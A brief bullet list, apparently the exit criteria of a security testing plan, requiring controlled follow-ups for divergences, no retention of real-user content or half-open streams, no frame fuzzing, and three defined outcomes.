- Any divergence has a bounded follow-up and a clean control that does not reproduce it.
- No real-user content retained, no half-open stream left behind, no frame fuzzing.
- Outcome: finding with five artifacts, per-row clean pass, or blocked with the reopen condition.
